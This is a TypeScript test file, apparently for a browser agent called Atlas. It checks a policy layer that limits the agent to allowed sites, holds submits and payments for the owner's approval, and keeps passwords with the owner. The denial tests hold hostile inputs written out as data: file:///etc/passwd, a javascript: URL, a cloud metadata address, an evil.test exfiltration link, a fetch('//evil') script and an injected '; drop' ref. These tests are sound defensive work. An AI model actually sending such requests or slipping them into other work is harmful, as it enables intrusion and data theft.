import { afterAll, beforeAll, describe, expect, it } from "vitest";
import type { AddressInfo } from "node:net";
import { freshDb } from "./helpers";
import type { Sql } from "../src/db/client";
import { actionHash, checkUrl, decide, requiredEmpty } from "../src/tasks/policy";
import { ActionZ, ProposalZ, TaskSpecZ, type Observation, type PageElement } from "../src/tasks/schemas";
import { answerTask, claimTask, controlTask, createTask, decideApproval, findReceipt, reapLostTasks, runTask, verifyFields, type TaskModel } from "../src/tasks/agent";
import { correctApproval } from "../src/tasks/store";
import { AtlasProvider, extractJson } from "../src/ai/atlas";
import { createBench } from "../../../ml/atlasbench/server.mjs";

const spec = (o: Record<string, unknown> = {}) => TaskSpecZ.parse({ goal: "Apply", startUrl: "https://jobs.example.com/apply", allowedDomains: ["example.com"], ...o });
const obs = (elements: Partial<PageElement>[], url = "https://jobs.example.com/apply", rev = 1): Observation =>
  ({ rev, url, title: "t", text: "", at: "", elements: elements.map((e, i) => ({ ref: `e${i + 1}`, tag: "input", role: "textbox", name: "", ...e })) });

describe("tasks: where a task's browser may go", () => {
  it("only the task's own sites, over https", () => {
    expect(checkUrl("https://jobs.example.com/x", spec()).ok).toBe(true);
    expect(checkUrl("https://example.com.evil.test/x", spec()).ok).toBe(false);
    expect(checkUrl("https://other.test/", spec()).ok).toBe(false);
    expect(checkUrl("http://jobs.example.com/x", spec()).ok).toBe(false);
    expect(checkUrl("file:///etc/passwd", spec()).ok).toBe(false);
    expect(checkUrl("javascript:alert(1)", spec()).ok).toBe(false);
    expect(checkUrl("https://user:pw@jobs.example.com/", spec()).ok).toBe(false);
  });
  it("never private, internal or metadata addresses, even if a task lists them", () => {
    for (const u of ["http://169.254.169.254/latest/meta-data/", "https://10.0.0.5/", "https://192.168.1.1/", "https://[::1]/", "https://[fd00::1]/", "https://db.internal/", "http://localhost:3000/", "http://127.0.0.1:5432/"])
      expect(checkUrl(u, spec({ allowedDomains: ["169.254.169.254", "10.0.0.5", "192.168.1.1", "::1", "fd00::1", "db.internal", "localhost", "127.0.0.1", "example.com"] })).ok, u).toBe(false);
  });
  it("this computer's test sites only in development, and never on a hosted Atlas", () => {
    const dev = spec({ startUrl: "http://127.0.0.1:4810/", allowedDomains: ["127.0.0.1"], allowLoopback: true });
    expect(checkUrl("http://127.0.0.1:4810/jobs", dev).ok).toBe(true);
    expect(checkUrl("http://127.0.0.1:4810/jobs", dev, { hosted: true }).ok).toBe(false);
  });
});

describe("tasks: what a task may do is decided outside the model", () => {
  const form = [{ name: "Full name", value: "", required: true, inForm: true }, { name: "Password", type: "password", inForm: true }, { name: "Submit application", tag: "button", role: "button", type: "submit", inForm: true },
    { name: "Save draft", tag: "button", role: "button", type: "button", inForm: true }, { name: "Country", tag: "select", role: "combobox", value: "Select…", options: ["Select…", "Canada", "Kenya"], inForm: true },
    { name: "Careers at Evil", tag: "a", role: "link", href: "https://evil.test/steal" }, { name: "Verification code", inForm: true }, { name: "Pay now", tag: "button", role: "button", type: "button", disabled: true }];
  const known = { facts: [{ key: "name", label: "Full name", value: "Jordan Avery Ellis" }] };
  it("typing a fact into a form is preparation; nothing leaves", () => expect(decide({ action: "fill", ref: "e1", text: "jordan avery  ellis" }, obs(form), spec(known))).toMatchObject({ decision: "allow", risk: "prepare" }));
  it("a value that is not one of the owner's facts is refused in a short field; long text may be drafted; words from the goal are fine", () => {
    expect(decide({ action: "fill", ref: "e1", text: "05/20/2028" }, obs(form), spec(known))).toMatchObject({ decision: "deny", risk: "prepare" });
    expect(decide({ action: "fill", ref: "e1", text: "A short note I drafted." }, obs([{ name: "Notes", tag: "textarea", inForm: true }]), spec(known))).toMatchObject({ decision: "allow" });
    expect(decide({ action: "fill", ref: "e1", text: "Dana Lee" }, obs([{ name: "Find a person" }]), spec({ goal: "Update the record for Dana Lee" }))).toMatchObject({ decision: "allow" });
  });
  it("a fact written the way the field wants it is still that fact; a changed date is not", () => {
    const f = spec({ facts: [{ key: "start", label: "Start", value: "20 January 2027" }, { key: "grad", label: "Graduation", value: "May 2028" }, { key: "phone", label: "Phone", value: "(555) 555-0121" }, { key: "amount", label: "Amount", value: "16750" }] });
    for (const ok of ["2027-01-20", "20/01/2027", "01/20/2027", "05/2028", "2028-05", "555-555-0121", "$16,750"]) expect([ok, decide({ action: "fill", ref: "e1", text: ok }, obs(form), f).decision]).toEqual([ok, "allow"]);
    for (const bad of ["05/20/2028", "21/01/2027", "2027", "16570", "June 2028"]) expect([bad, decide({ action: "fill", ref: "e1", text: bad }, obs(form), f).decision]).toEqual([bad, "deny"]);
  });
  it("a question about something optional is refused, unless the owner's goal brought it up", () => {
    const page = obs([{ name: "Phone", value: "", inForm: true }, { name: "Gender", value: "", inForm: true }]);
    expect(decide({ action: "ask_user", question: "What is your gender for this application?" }, page, spec({ goal: "Fill in the application form" })).decision).toBe("deny");
    expect(decide({ action: "ask_user", question: "What is the contact's new phone number?" }, page, spec({ goal: "Update the record for Dana. Their phone number changed too." })).decision).toBe("pause");
  });
  it("a group of radio buttons is one required question, answered once any choice is picked", () => {
    const radios = (picked: boolean) => obs([{ name: "Work authorization *: Yes", role: "radio", type: "radio", required: true, checked: picked }, { name: "Work authorization *: No", role: "radio", type: "radio", required: true, checked: false }]);
    expect(requiredEmpty(radios(false)).map((e) => e.name)).toEqual(["Work authorization *"]);
    expect(requiredEmpty(radios(true))).toEqual([]);
    // The site's own mark (a legend or label ending in an asterisk) counts when the attribute is missing.
    expect(requiredEmpty(obs([{ name: "Team *: Research", role: "radio", type: "radio", checked: false }, { name: "Team *: Workshop", role: "radio", type: "radio", checked: false }, { name: "Notes", value: "" }])).map((e) => e.name)).toEqual(["Team *"]);
  });
  it("a button that only looks something up needs no OK; a plain button in a form does not send it", () => {
    expect(decide({ action: "click", ref: "e1" }, obs([{ name: "Search", tag: "button", role: "button", type: "submit", inForm: true }]), spec())).toMatchObject({ decision: "allow", risk: "read" });
    expect(decide({ action: "click", ref: "e1" }, obs([{ name: "Organisation type", tag: "button", role: "button", type: "button", inForm: true }]), spec())).toMatchObject({ decision: "allow", risk: "read" });
    expect(decide({ action: "click", ref: "e1" }, obs([{ name: "Search and delete", tag: "button", role: "button", type: "submit", inForm: true }]), spec())).toMatchObject({ decision: "needs_approval" });
    // "Do not send it yet" in the owner's request: a send button is refused outright, a draft button still goes to the owner, and a request without it is unchanged.
    const btn = (name: string) => obs([{ name, tag: "button", role: "button", type: "submit", inForm: true }]);
    const draft = spec({ goal: "Start the grant application and save it as a draft. Do not send it yet." });
    expect(decide({ action: "click", ref: "e1" }, btn("Submit application"), draft)).toMatchObject({ decision: "deny" });
    expect(decide({ action: "click", ref: "e1" }, btn("Save draft"), draft)).toMatchObject({ decision: "needs_approval" });
    expect(decide({ action: "click", ref: "e1" }, btn("Submit application"), spec())).toMatchObject({ decision: "needs_approval", risk: "consequential" });
    expect(decide({ action: "click", ref: "e1" }, btn("Pay now"), spec({ goal: "Download invoice INV-1. Do not pay anything." }))).toMatchObject({ decision: "deny" });
    expect(decide({ action: "check", ref: "e1", checked: true }, obs([{ name: "I certify under penalty of perjury that this is true *", role: "checkbox", type: "checkbox", checked: false }]), spec({ goal: "Register the vendor." }))).toMatchObject({ decision: "needs_approval", risk: "consequential" });
    expect(requiredEmpty(obs([{ name: "I certify under penalty of perjury that this is true *", role: "checkbox", type: "checkbox", checked: false }]))).toEqual([]);
    expect(decide({ action: "click", ref: "e1" }, btn("Settle balance now"), spec({ goal: "Download invoice INV-1." }))).toMatchObject({ decision: "deny" });
    expect(decide({ action: "click", ref: "e1" }, btn("Pay now"), spec({ goal: "Pay invoice INV-1." }))).toMatchObject({ decision: "needs_approval" });
    for (const goal of ["Find the invoice for Calibration service and download it. Leave payments and bank details alone.", "Get me the PDF of the invoice for April. Download only.", "Download the paid invoice."])
      expect(decide({ action: "click", ref: "e1" }, btn("Settle balance now"), spec({ goal })), goal).toMatchObject({ decision: "deny" });
  });
  it("passwords and codes are the owner's, whatever the model proposes", () => {
    expect(decide({ action: "fill", ref: "e2", text: "hunter2" }, obs(form), spec())).toMatchObject({ decision: "pause", risk: "credential", status: "waiting_for_login" });
    expect(decide({ action: "fill", ref: "e7", text: "123456" }, obs(form), spec())).toMatchObject({ decision: "pause", risk: "credential" });
  });
  it("submitting always waits for the owner, even when the task allows writes", () => {
    expect(decide({ action: "click", ref: "e3" }, obs(form), spec())).toMatchObject({ decision: "needs_approval", risk: "consequential" });
    expect(decide({ action: "click", ref: "e3" }, obs(form), spec({ allow: ["read", "prepare", "external_write"] }))).toMatchObject({ decision: "needs_approval", risk: "consequential" });
  });
  it("saving a draft is a write to the site: asked by default, allowed only when the task says so", () => {
    expect(decide({ action: "click", ref: "e4" }, obs(form), spec())).toMatchObject({ decision: "needs_approval", risk: "external_write" });
    expect(decide({ action: "click", ref: "e4" }, obs(form), spec({ allow: ["read", "prepare", "external_write"] }))).toMatchObject({ decision: "allow", risk: "external_write" });
  });
  it("refuses links off the task's sites, choices that don't exist, switched-off buttons, unknown elements and stale pages", () => {
    expect(decide({ action: "click", ref: "e6" }, obs(form), spec()).decision).toBe("deny");
    expect(decide({ action: "select", ref: "e5", option: "Atlantis" }, obs(form), spec()).decision).toBe("deny");
    expect(decide({ action: "select", ref: "e5", option: "Kenya" }, obs(form), spec()).decision).toBe("allow");
    expect(decide({ action: "click", ref: "e8" }, obs(form), spec()).decision).toBe("deny");
    expect(decide({ action: "click", ref: "e99" }, obs(form), spec()).decision).toBe("deny");
    expect(decide({ action: "fill", ref: "e1", text: "x" }, obs(form, undefined, 2), spec(), { proposedForRev: 1 }).decision).toBe("deny");
    expect(decide({ action: "open_url", url: "http://169.254.169.254/" }, obs(form), spec()).decision).toBe("deny");
    expect(decide({ action: "upload", ref: "e1", handle: "secrets" }, obs(form), spec()).decision).toBe("deny");
  });
  it("only interrupts the owner for something the form requires", () => {
    expect(decide({ action: "ask_user", question: "What is your name?" }, obs(form), spec()).decision).toBe("pause");
    expect(decide({ action: "ask_user", question: "What password should I type?" }, obs([{ name: "Notes", value: "" }]), spec()).decision).toBe("deny");
  });
  it("putting the cursor in a field sends nothing; in a password field it is still the owner's", () => {
    expect(decide({ action: "focus", ref: "e1" }, obs(form), spec())).toMatchObject({ decision: "allow", risk: "read" });
    expect(decide({ action: "focus", ref: "e2" }, obs(form), spec())).toMatchObject({ decision: "pause", risk: "credential" });
    expect(decide({ action: "focus", ref: "e99" }, obs(form), spec()).decision).toBe("deny");
  });
  it("a model can only ask for the listed actions", () => {
    for (const bad of [{ action: "run_shell", cmd: "ls" }, { action: "evaluate", script: "fetch('//evil')" }, { action: "fill", ref: "#id; drop", text: "x" }, { action: "click" }, { action: "fill", ref: "e1", option: "x" }])
      expect(ActionZ.safeParse(bad).success, JSON.stringify(bad)).toBe(false);
    expect(ProposalZ.safeParse({ why: "", step: { action: "click", ref: "e3" } }).success).toBe(true);
  });
  it("an approval's fingerprint changes when the task, the action, the page or any answer changes", () => {
    const a = { action: "click", ref: "e3" } as const;
    const base = actionHash("t1", a, obs(form));
    expect(actionHash("t1", a, obs(form))).toBe(base);
    expect(actionHash("t2", a, obs(form))).not.toBe(base);
    expect(actionHash("t1", { action: "click", ref: "e4" }, obs(form))).not.toBe(base);
    expect(actionHash("t1", a, obs(form, "https://jobs.example.com/other"))).not.toBe(base);
    expect(actionHash("t1", a, obs([{ ...form[0], value: "Changed after approval" }, ...form.slice(1)]))).not.toBe(base);
  });
});

describe("tasks: outcomes come from the page", () => {
  it("compares what was entered with what the page holds now", () => {
    const entered = new Map([["Full name", { value: "Jordan Ellis", source: "full_name" }], ["Email", { value: "j@example.com", source: "email" }]]);
    expect(verifyFields(entered, obs([{ name: "Full name", value: "Jordan Ellis" }, { name: "Email", value: "j@example.com" }])).outcome).toBe("verified");
    // After a save the form is gone: fields that are no longer on the page are not counted as wrong.
    expect(verifyFields(entered, obs([{ name: "Search", value: "" }])).outcome).toBe("unknown");
    expect(verifyFields(entered, obs([{ name: "Email", value: "j@example.com" }])).outcome).toBe("verified");
    const partial = verifyFields(entered, obs([{ name: "Full name", value: "Someone Else" }, { name: "Email", value: "j@example.com" }, { name: "Phone", value: "", required: true }]));
    expect(partial.outcome).toBe("partial");
    expect(partial.notes).toEqual(["Required and still empty: Phone"]);
    expect(verifyFields(new Map(), obs([])).outcome).toBe("unknown");
  });
  it("a receipt is only what the site says, never what the model says", () => {
    expect(findReceipt({ ...obs([]), text: "Thank you for applying\nYour application was received. Confirmation number: NW-00001" })).toMatch(/Thank you for applying/);
    expect(findReceipt({ ...obs([]), text: "Software Engineering Intern\nSubmit application" })).toBeNull();
  });
});

describe("atlas models: the built-in provider", () => {
  it("reads the JSON object out of a model's text", () => {
    expect(extractJson('<think>hmm {"a":1}</think>```json\n{"why":"x","step":{"action":"done","summary":"a } b"}}\n```')).toEqual({ why: "x", step: { action: "done", summary: "a } b" } });
    expect(() => extractJson("no json here")).toThrow();
  });
  it("refuses to research blind and says so when the service is off", async () => {
    const p = new AtlasProvider({ baseUrl: "http://127.0.0.1:9/v1", timeoutMs: 500, search: [] }); // no search service, whatever .env has
    await expect(p.execute({ instructions: "", input: "", schema: {}, schemaName: "x", webSearch: true })).rejects.toThrow(/can't search the web/);
    await expect(p.execute({ instructions: "", input: "", schema: {}, schemaName: "x", webSearch: false })).rejects.toThrow(/did not answer/);
    expect((await p.validateConnection()).ok).toBe(false);
    await expect(p.execute({ instructions: "", input: "", schema: {}, schemaName: "x", webSearch: false, model: "gpt-9" })).rejects.toThrow(/not an Atlas model/);
  });
  it("asks once more, sampled, when an answer is cut off in a loop; a second cut-off is an error", async () => {
    const { createServer } = await import("node:http");
    const temps: number[] = [];
    let good = true;
    const srv = createServer((req, res) => {
      let b = ""; req.on("data", (c) => (b += c)); req.on("end", () => {
        temps.push(JSON.parse(b).temperature);
        const cut = temps.length === 1 || !good;
        res.setHeader("content-type", "application/json");
        res.end(JSON.stringify({ choices: [{ finish_reason: cut ? "length" : "stop", message: { content: cut ? '{"a": ["x", "x", "x' : '{"a": []}' } }] }));
      });
    });
    await new Promise<void>((r) => srv.listen(0, "127.0.0.1", r));
    const p = new AtlasProvider({ baseUrl: `http://127.0.0.1:${(srv.address() as AddressInfo).port}/v1` });
    const req = { instructions: "", input: "", schema: {}, schemaName: "x", webSearch: false };
    expect((await p.execute(req)).output).toEqual({ a: [] });
    expect(temps).toEqual([0, 0.7]);
    good = false;
    await expect(p.execute(req)).rejects.toThrow(/cut off/);
    expect(temps).toHaveLength(4);
    srv.close();
  });
});

/**
 * A SCRIPTED stand-in for the model (not a model, and never reported as one): it reads the element list the real model
 * would get and answers with fixed steps, so the engine's rules can be tested exactly. Real-model runs: `pnpm tasks:slice`.
 */
function scripted(steps: (find: (name: RegExp) => string, input: string) => Record<string, unknown>[]): TaskModel & { calls: number } {
  let i = 0;
  return {
    id: "scripted-test", calls: 0,
    async execute(req) {
      this.calls++;
      const find = (name: RegExp) => req.input.split("\n").find((l) => /^e\d+ /.test(l) && name.test(l))?.split(" ")[0] ?? "e999";
      const all = steps(find, req.input);
      const step = all[Math.min(i++, all.length - 1)];
      return { output: { why: "scripted", step }, rawText: "", sessionId: null, model: "scripted-test", usage: null, usageSource: "unavailable", toolCalls: 0, durationMs: 1 };
    },
  };
}

describe("tasks: a real browser on the AtlasBench job form (scripted stand-in for the model)", () => {
  let sql: Sql, base: string, ws: string;
  const bench = createBench();
  beforeAll(async () => {
    sql = await freshDb();
    await new Promise<void>((r) => bench.server.listen(0, "127.0.0.1", r));
    base = `http://127.0.0.1:${(bench.server.address() as AddressInfo).port}`;
    [{ id: ws }] = await sql<{ id: string }[]>`insert into workspaces (name) values ('t') returning id`;
  });
  afterAll(async () => { bench.server.close(); await sql.end(); });

  const facts = [{ key: "full_name", label: "Full name", value: "Jordan Avery Ellis" }, { key: "email", label: "Email", value: "jordan.ellis@example.com" }, { key: "university", label: "University", value: "Halden University" },
    { key: "major", label: "Major", value: "Computer Science" }, { key: "graduation", label: "Expected graduation", value: "May 2028" }, { key: "work_auth", label: "Authorized to work in the US", value: "Yes" }];
  const fillAll = (find: (n: RegExp) => string) => [
    { action: "fill", ref: find(/Full name|legal name/), text: "Jordan Avery Ellis" }, { action: "fill", ref: find(/mail/i), text: "jordan.ellis@example.com" }, { action: "fill", ref: find(/University|School/), text: "Halden University" },
    { action: "fill", ref: find(/Major|Field of study/), text: "Computer Science" }, { action: "fill", ref: find(/graduation/i), text: "May 2028" }, { action: "fill", ref: find(/authorized/), text: "Yes" },
  ];
  const start = async (layout: string, o: Record<string, unknown> = {}) => {
    bench.state.submissions.length = 0;
    bench.state.requests.length = 0;
    const id = await createTask(sql, { workspaceId: ws, spec: { goal: "Apply", startUrl: `${base}/jobs/apply?layout=${layout}`, allowedDomains: ["127.0.0.1"], allowLoopback: true, facts, budget: { maxSteps: 20, maxMinutes: 1 }, ...o } });
    return { id, task: (await claimTask(sql, "test"))! };
  };
  /** Stands in for the owner: decides the first approval request that appears. */
  const owner = (taskId: string, approve: boolean, before?: () => Promise<unknown>) => {
    const t = setInterval(async () => {
      const [ap] = await sql<{ id: string }[]>`select id from task_approvals where task_id = ${taskId} and status = 'pending'`;
      if (ap) { clearInterval(t); await before?.(); await decideApproval(sql, ws, ap.id, approve); }
    }, 100);
    return () => clearInterval(t);
  };
  const row = async (id: string) => (await sql`select status, status_reason, result, steps_used from tasks where id = ${id}`)[0];

  it("prepares the form, stops at Submit, and submits exactly once after the owner's OK; the receipt is the site's", async () => {
    const { id, task } = await start("a");
    const stop = owner(id, true);
    const status = await runTask(sql, task, { model: scripted((f) => [...fillAll(f), { action: "click", ref: f(/Submit application/) }]), pollMs: 100 });
    stop();
    expect(status).toBe("completed");
    expect(bench.state.submissions).toHaveLength(1);
    expect(bench.state.submissions[0].data).toMatchObject({ full_name: "Jordan Avery Ellis", email: "jordan.ellis@example.com", university: "Halden University", major: "Computer Science", graduation: "May 2028", work_auth: "Yes", gender: "", notes: "" });
    const t = await row(id);
    expect(t.result.receipt).toMatch(/NW-00001|Thank you for applying/);
    expect((await sql`select status from task_approvals where task_id = ${id}`).map((r) => r.status)).toEqual(["used"]);
    // The used approval cannot be decided or used a second time (double click).
    const [ap] = await sql<{ id: string }[]>`select id from task_approvals where task_id = ${id}`;
    expect(await decideApproval(sql, ws, ap.id, true)).toBe(false);
    expect((await sql`select 1 from task_artifacts where task_id = ${id} and kind = 'screenshot'`).length).toBeGreaterThan(5);
  }, 60_000);

  it("a different layout of the same form works with no site-specific code", async () => {
    const { id, task } = await start("b");
    const stop = owner(id, true);
    expect(await runTask(sql, task, { model: scripted((f) => [...fillAll(f), { action: "click", ref: f(/Submit application/) }]), pollMs: 100 })).toBe("completed");
    stop();
    expect(bench.state.submissions[0].data).toMatchObject({ full_name: "Jordan Avery Ellis", work_auth: "Yes", gender: "" });
  }, 60_000);

  it("the owner says no: nothing reaches the site and the task says prepared, not submitted", async () => {
    const { id, task } = await start("a");
    const stop = owner(id, false);
    expect(await runTask(sql, task, { model: scripted((f) => [...fillAll(f), { action: "click", ref: f(/Submit application/) }]), pollMs: 100 })).toBe("prepared");
    stop();
    expect(bench.state.submissions).toHaveLength(0);
    expect((await row(id)).result.submitted).toBe(false);
  }, 60_000);

  it("another workspace cannot approve, answer, pause or cancel this task", async () => {
    const [{ id: other }] = await sql<{ id: string }[]>`insert into workspaces (name) values ('other') returning id`;
    const { id, task } = await start("a");
    let crossTenant: boolean[] = [];
    const t = setInterval(async () => {
      const [ap] = await sql<{ id: string }[]>`select id from task_approvals where task_id = ${id} and status = 'pending'`;
      if (!ap) return;
      clearInterval(t);
      crossTenant = [await decideApproval(sql, other, ap.id, true), await controlTask(sql, other, id, "cancel"), await answerTask(sql, other, id, "x")];
      await decideApproval(sql, ws, ap.id, false);
    }, 100);
    await runTask(sql, task, { model: scripted((f) => [...fillAll(f), { action: "click", ref: f(/Submit application/) }]), pollMs: 100 });
    clearInterval(t);
    expect(crossTenant).toEqual([false, false, false]);
    expect(bench.state.submissions).toHaveLength(0);
  }, 60_000);

  it("an answer changed after the OK cancels the OK: nothing is submitted with a payload the owner didn't see", async () => {
    const { id, task } = await start("a");
    let session: { page: { fill: (s: string, v: string) => Promise<void> } } | undefined;
    // The "owner" edits the live page between the request and the OK (as in a takeover), then approves the old request.
    const model = scripted((f) => [...fillAll(f), { action: "click", ref: f(/Submit application/) }, { action: "done", summary: "stopped" }, { action: "done", summary: "stopped" }]);
    const { BrowserSession } = await import("../src/tasks/browser");
    const open = BrowserSession.open.bind(BrowserSession);
    BrowserSession.open = async (...a: Parameters<typeof open>) => (session = await open(...a)) as never;
    const stop = owner(id, true, async () => session!.page.fill("#major", "Changed after the request"));
    const status = await runTask(sql, task, { model, pollMs: 100 });
    stop();
    BrowserSession.open = open;
    expect(bench.state.submissions).toHaveLength(0);
    expect((await sql`select status from task_approvals where task_id = ${id} order by created_at`).map((r) => r.status)[0]).toBe("invalidated");
    expect(["prepared", "partial"]).toContain(status);
  }, 60_000);

  it("one fact answers one question: the same value is refused for a second, differently named field", async () => {
    const { id, task } = await start("a", { budget: { maxSteps: 8, maxMinutes: 1 } });
    const model = scripted((f) => [{ action: "fill", ref: f(/Full name/), text: "Jordan Avery Ellis" }, { action: "fill", ref: f(/University/), text: "Jordan Avery Ellis" }, { action: "done", summary: "stopped" }, { action: "done", summary: "stopped" }]);
    // The stand-in stops with required fields empty, so Atlas asks the owner; this owner cancels instead of answering.
    const owner = setInterval(() => void sql`update tasks set control = 'cancel' where id = ${id} and status = 'waiting_for_input'`.catch(() => {}), 200);
    expect(await runTask(sql, task, { model, pollMs: 100 })).toBe("cancelled");
    clearInterval(owner);
    expect((await sql`select decision_reason from task_steps where task_id = ${id} and decision = 'pause'`)[0].decision_reason).toMatch(/What should go in "/);
    const steps = await sql`select decision, decision_reason from task_steps where task_id = ${id} and proposal->'step'->>'action' = 'fill' order by seq`;
    expect(steps.map((s) => s.decision)).toEqual(["allow", "deny"]);
    expect(steps[1].decision_reason).toMatch(/already the answer to/);
  }, 60_000);

  it("when the model stops with a required field empty, Atlas asks the owner and enters the answer itself", async () => {
    const { id, task } = await start("a", { budget: { maxSteps: 14, maxMinutes: 1 } });
    const [{ workspace_id }] = await sql`select workspace_id from tasks where id = ${id}`;
    const model = scripted((f) => [{ action: "fill", ref: f(/Full name/), text: "Jordan Avery Ellis" }, ...Array.from({ length: 8 }, () => ({ action: "done" as const, summary: "stopped" }))]);
    let asked = 0;
    const owner = setInterval(async () => {
      const [t] = await sql`select status from tasks where id = ${id}`;
      if (t?.status !== "waiting_for_input") return;
      if (asked++ === 0) await answerTask(sql, workspace_id, id, "jordan.ellis@example.com"); else await sql`update tasks set control = 'cancel' where id = ${id}`;
    }, 200);
    expect(await runTask(sql, task, { model, pollMs: 100 })).toBe("cancelled");
    clearInterval(owner);
    const [own] = await sql`select proposal, receipt, decision from task_steps where task_id = ${id} and model like 'Atlas (the owner%'`;
    expect(own).toMatchObject({ decision: "allow", proposal: { step: { action: "fill", text: "jordan.ellis@example.com" } }, receipt: { ok: true, valueAfter: "jordan.ellis@example.com" } });
    expect(bench.state.submissions).toHaveLength(0);
  }, 60_000);

  it("types into a rich editor (contenteditable) and reads the text back", async () => {
    const { createServer } = await import("node:http");
    const srv = createServer((_req, res) => { res.setHeader("content-type", "text/html"); res.end(`<h1>Notes</h1><div contenteditable="true" aria-label="Note body" style="min-height:40px">old</div>`); });
    await new Promise<void>((r) => srv.listen(0, "127.0.0.1", r));
    const { id, task } = await start("a", { goal: "Write a short note about birds.", startUrl: `http://127.0.0.1:${(srv.address() as AddressInfo).port}/`, facts: [], budget: { maxSteps: 4, maxMinutes: 1 } });
    const stop = owner(id, true);
    await runTask(sql, task, { model: scripted((f) => [{ action: "fill", ref: f(/Note body/), text: "Birds are feathered animals." }, ...Array.from({ length: 3 }, () => ({ action: "done" as const, summary: "written" }))]), pollMs: 100 });
    stop();
    srv.close();
    const [st] = await sql`select receipt from task_steps where task_id = ${id} and proposal->'step'->>'action' = 'fill'`;
    expect(st.receipt).toMatchObject({ ok: true, valueAfter: "Birds are feathered animals." });
  }, 60_000);

  it("a list value ticked as separate boxes counts as entered: no 'Not entered yet' for it", async () => {
    const { createServer } = await import("node:http");
    const srv = createServer((_req, res) => { res.setHeader("content-type", "text/html"); res.end(`<form><fieldset><legend>Toppings</legend><label><input type="checkbox" name="t" value="o"> Onion</label><label><input type="checkbox" name="t" value="m"> Mushroom</label></fieldset><button type="button">Save</button></form>`); });
    await new Promise<void>((r) => srv.listen(0, "127.0.0.1", r));
    const { id, task } = await start("a", { goal: "Tick my toppings and save.", startUrl: `http://127.0.0.1:${(srv.address() as AddressInfo).port}/`, facts: [{ key: "toppings", label: "Toppings", value: "Onion and Mushroom", source: "test" }], budget: { maxSteps: 6, maxMinutes: 1 } });
    const stop = owner(id, true);
    await runTask(sql, task, { model: scripted((f) => [{ action: "check", ref: f(/Onion/), checked: true }, { action: "check", ref: f(/Mushroom/), checked: true }, { action: "click", ref: f(/Save/) }, ...Array.from({ length: 4 }, () => ({ action: "done" as const, summary: "stopped" }))]), pollMs: 100 });
    stop();
    srv.close();
    const steps = await sql`select decision_reason from task_steps where task_id = ${id}`;
    expect(steps.some((s) => /Not entered yet/.test(s.decision_reason ?? ""))).toBe(false);
  }, 60_000);

  it("saving while a given value is entered nowhere and the form goes on: named once, then Atlas opens the next page itself", async () => {
    const { createServer } = await import("node:http");
    const srv = createServer((req, res) => {
      res.setHeader("content-type", "text/html");
      res.end(req.url === "/p2" ? `<form><label>Contact <input name="c"></label><button type="button">Save progress</button></form>`
        : `<form><label>Company <input name="n"></label><button type="button">Save progress</button><button type="button" onclick="location.href='/p2'">Continue</button></form>`);
    });
    await new Promise<void>((r) => srv.listen(0, "127.0.0.1", r));
    const two = [{ key: "company", label: "Company", value: "Amberglass Ltd.", source: "test" }, { key: "contact", label: "Contact", value: "Bram Brackenmoor", source: "test" }];
    const { id, task } = await start("a", { goal: "Enter the company and contact and save the draft.", startUrl: `http://127.0.0.1:${(srv.address() as AddressInfo).port}/`, facts: two, budget: { maxSteps: 8, maxMinutes: 1 } });
    const stop = owner(id, true);
    await runTask(sql, task, { model: scripted((f) => [{ action: "fill", ref: f(/Company/), text: "Amberglass Ltd." }, { action: "click", ref: f(/Save progress/) }, { action: "click", ref: f(/Save progress/) }, ...Array.from({ length: 6 }, () => ({ action: "done" as const, summary: "stopped" }))]), pollMs: 100 });
    stop();
    srv.close();
    const steps = await sql`select decision, decision_reason, proposal, receipt from task_steps where task_id = ${id} order by seq`;
    expect(steps.find((s) => s.decision === "deny")?.decision_reason).toMatch(/^Not entered yet: Contact$/);
    expect(steps.find((s) => /opens "Continue" before saving/.test(s.proposal?.why ?? ""))?.decision).toBe("needs_approval");
    expect(steps.find((s) => s.receipt?.target === "Continue")?.receipt.observed).toMatch(/\/p2/);
  }, 60_000);

  it("the request names one invoice and the model reaches for another: refused each time, never downloaded, ends blocked", async () => {
    const { createServer } = await import("node:http");
    let fetched = 0;
    const srv = createServer((req, res) => {
      if (req.url !== "/") fetched++;
      res.setHeader("content-type", "text/html");
      res.end(`<a href="/f/INV-2026-0002.pdf">Get PDF for INV-2026-0002</a>`);
    });
    await new Promise<void>((r) => srv.listen(0, "127.0.0.1", r));
    const { id, task } = await start("a", { goal: "Download invoice INV-2026-0001. Do not pay anything.", startUrl: `http://127.0.0.1:${(srv.address() as AddressInfo).port}/`, facts: [], budget: { maxSteps: 8, maxMinutes: 1 } });
    expect(await runTask(sql, task, { model: scripted((f) => Array.from({ length: 6 }, () => ({ action: "click" as const, ref: f(/INV-2026-0002/) }))), pollMs: 100 })).toBe("blocked");
    srv.close();
    expect(fetched).toBe(0);
    expect((await sql`select decision_reason from task_steps where task_id = ${id} and decision = 'deny' limit 1`)[0].decision_reason).toBe("The request names INV-2026-0001; this is INV-2026-0002.");
    expect((await row(id)).status_reason).toMatch(/could not find INV-2026-0001/);
  }, 60_000);

  it("a file link in a row that does not match what the owner gave (other month, other description) is refused", async () => {
    const { createServer } = await import("node:http");
    let fetched = 0;
    const srv = createServer((req, res) => {
      if (req.url !== "/") fetched++;
      res.setHeader("content-type", "text/html");
      res.end(`<ul><li><strong>Workshop consumables</strong> — 14 March 2026 — <a href="/f/1.pdf">Download statement A</a></li><li><strong>Calibration service</strong> — 2 April 2026 — <a href="/f/2.pdf">Download statement B</a></li></ul>`);
    });
    await new Promise<void>((r) => srv.listen(0, "127.0.0.1", r));
    const wanted = [{ key: "d", label: "Invoice is for", value: "Workshop consumables", source: "test" }, { key: "m", label: "Invoice month", value: "April 2026", source: "test" }];
    const { id, task } = await start("a", { goal: "Download the invoice for Workshop consumables (April 2026).", startUrl: `http://127.0.0.1:${(srv.address() as AddressInfo).port}/`, facts: wanted, budget: { maxSteps: 8, maxMinutes: 1 } });
    await runTask(sql, task, { model: scripted((f) => [{ action: "click", ref: f(/statement A/) }, { action: "click", ref: f(/statement B/) }, ...Array.from({ length: 4 }, () => ({ action: "done" as const, summary: "stopped" }))]), pollMs: 100 });
    srv.close();
    expect(fetched).toBe(0);
    expect((await sql`select decision_reason from task_steps where task_id = ${id} and decision = 'deny' order by seq limit 2`).map((r) => r.decision_reason)).toEqual(['This row is not the one for Invoice month: "April 2026".', 'This row is not the one for Invoice is for: "Workshop consumables".']);
  }, 60_000);

  it("an owner's \"I don't know\" is never typed into the form", async () => {
    const { id, task } = await start("a", { budget: { maxSteps: 14, maxMinutes: 1 } });
    const [{ workspace_id }] = await sql`select workspace_id from tasks where id = ${id}`;
